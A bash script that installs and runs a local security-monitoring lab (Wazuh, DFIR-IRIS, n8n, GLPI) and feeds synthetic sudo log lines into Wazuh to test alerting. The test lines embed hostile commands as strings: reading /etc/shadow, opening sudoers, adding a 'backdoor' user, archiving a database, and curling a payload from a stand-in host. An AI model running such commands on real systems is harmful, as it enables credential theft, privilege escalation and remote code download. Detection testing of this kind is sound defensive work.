#!/usr/bin/env bash
set -e
ROOT="$(cd "$(dirname "$0")" && pwd)"
CMD="${1:-install}"

start_all() {
  docker compose -f "$ROOT/wazuh-docker/single-node/docker-compose.yml" up -d
  docker compose -f "$ROOT/iris-web/docker-compose.yml" up -d
  docker compose -f "$ROOT/core/docker-compose.yml" up -d
  docker compose -f "$ROOT/anvil-api/docker-compose.yml" up -d --build
  echo ""
  echo "Servicios activos:"
  echo " - Wazuh:      https://localhost:8443 (admin / SecretPassword)"
  echo " - n8n:        http://localhost:5678"
  echo " - DFIR-IRIS:  https://localhost:8444 (administrator)"
  echo " - GLPI:       http://localhost:8080  (glpi / glpi)"
  echo " - Haak_Anvil: http://localhost:8000/health"
}

stop_all() {
  docker compose -f "$ROOT/anvil-api/docker-compose.yml" stop
  docker compose -f "$ROOT/core/docker-compose.yml" stop
  docker compose -f "$ROOT/iris-web/docker-compose.yml" stop
  docker compose -f "$ROOT/wazuh-docker/single-node/docker-compose.yml" stop
  echo "Contenedores detenidos."
}

run_test() {
  echo "=== Enviando lote de 20 eventos reales a Wazuh ==="
  for i in $(seq 1 12); do
    TS=$(LC_ALL=C date "+%b %d %H:%M:%S")
    echo "$TS srv-haak-demo sudo: analista$i : 1 incorrect password attempt ; TTY=pts/0 ; PWD=/home/analista$i ; USER=root ; COMMAND=/bin/ls" | docker exec -i single-node-wazuh.manager-1 tee -a /var/log/sysnova_test.log >/dev/null
    sleep 1.2
  done
  CMDS=("/bin/cat /etc/shadow" "/usr/bin/passwd root" "/bin/chmod 777 /etc/sudoers" "/usr/sbin/useradd backdoor" "/bin/tar -czf /tmp/db.tar.gz /var/lib/mysql" "/usr/bin/curl http://malicioso.test/payload.sh")
  LAST_LINES=()
  for j in $(seq 1 6); do
    TS=$(LC_ALL=C date "+%b %d %H:%M:%S")
    LINE="$TS srv-pagos-0$j sudo: intruso$j : 3 incorrect password attempts ; TTY=pts/0 ; PWD=/root ; USER=root ; COMMAND=${CMDS[$((j-1))]}"
    echo "$LINE" | docker exec -i single-node-wazuh.manager-1 tee -a /var/log/sysnova_test.log >/dev/null
    LAST_LINES+=("$LINE")
    sleep 1.5
  done
  echo "${LAST_LINES[4]}" | docker exec -i single-node-wazuh.manager-1 tee -a /var/log/sysnova_test.log >/dev/null
  sleep 1.5
  echo "${LAST_LINES[5]}" | docker exec -i single-node-wazuh.manager-1 tee -a /var/log/sysnova_test.log >/dev/null
  echo "Lote completado. Revisa n8n, DFIR-IRIS y GLPI."
}

case "$CMD" in
  install)
    if [ ! -d "$ROOT/wazuh-docker" ]; then
      git clone https://github.com/wazuh/wazuh-docker.git -b v4.14.11 "$ROOT/wazuh-docker"
    fi
    WAZUH_DIR="$ROOT/wazuh-docker/single-node"
    sed -i.bak 's/443:5601/8443:5601/g' "$WAZUH_DIR/docker-compose.yml" && rm -f "$WAZUH_DIR/docker-compose.yml.bak"
    if [ ! -f "$WAZUH_DIR/config/wazuh_indexer_ssl_certs/root-ca.pem" ]; then
      (cd "$WAZUH_DIR" && docker compose -f generate-indexer-certs.yml run --rm generator)
    fi
    CONF="$WAZUH_DIR/config/wazuh_cluster/wazuh_manager.conf"
    if ! grep -q "sysnova_test.log" "$CONF"; then
      python3 -c "
c = open('$CONF').read()
s = open('$ROOT/wazuh_integration_snippet.xml').read()
i = c.rfind('</ossec_config>')
open('$CONF','w').write(c[:i] + '\n' + s + '\n' + c[i:])
"
    fi
    if [ ! -d "$ROOT/iris-web" ]; then
      git clone https://github.com/dfir-iris/iris-web.git "$ROOT/iris-web"
      (cd "$ROOT/iris-web" && git checkout v2.4.29 && cp .env.model .env && sed -i.bak 's/INTERFACE_HTTPS_PORT=443/INTERFACE_HTTPS_PORT=8444/g' .env && rm -f .env.bak && docker compose pull)
    fi
    start_all
    sleep 20
    docker cp "$CONF" single-node-wazuh.manager-1:/var/ossec/etc/ossec.conf
    docker exec single-node-wazuh.manager-1 chown root:wazuh /var/ossec/etc/ossec.conf
    docker exec single-node-wazuh.manager-1 chmod 660 /var/ossec/etc/ossec.conf
    docker exec single-node-wazuh.manager-1 touch /var/log/sysnova_test.log
    docker compose -f "$WAZUH_DIR/docker-compose.yml" restart wazuh.manager
    echo ""
    echo "Contrasena temporal DFIR-IRIS (usuario: administrator):"
    docker compose -f "$ROOT/iris-web/docker-compose.yml" logs app | grep "create_safe_admin" || true
    ;;
  start) start_all ;;
  stop)  stop_all ;;
  test)  run_test ;;
  *)     echo "Uso: ./sysnova_mac.sh {install|start|stop|test}" ;;
esac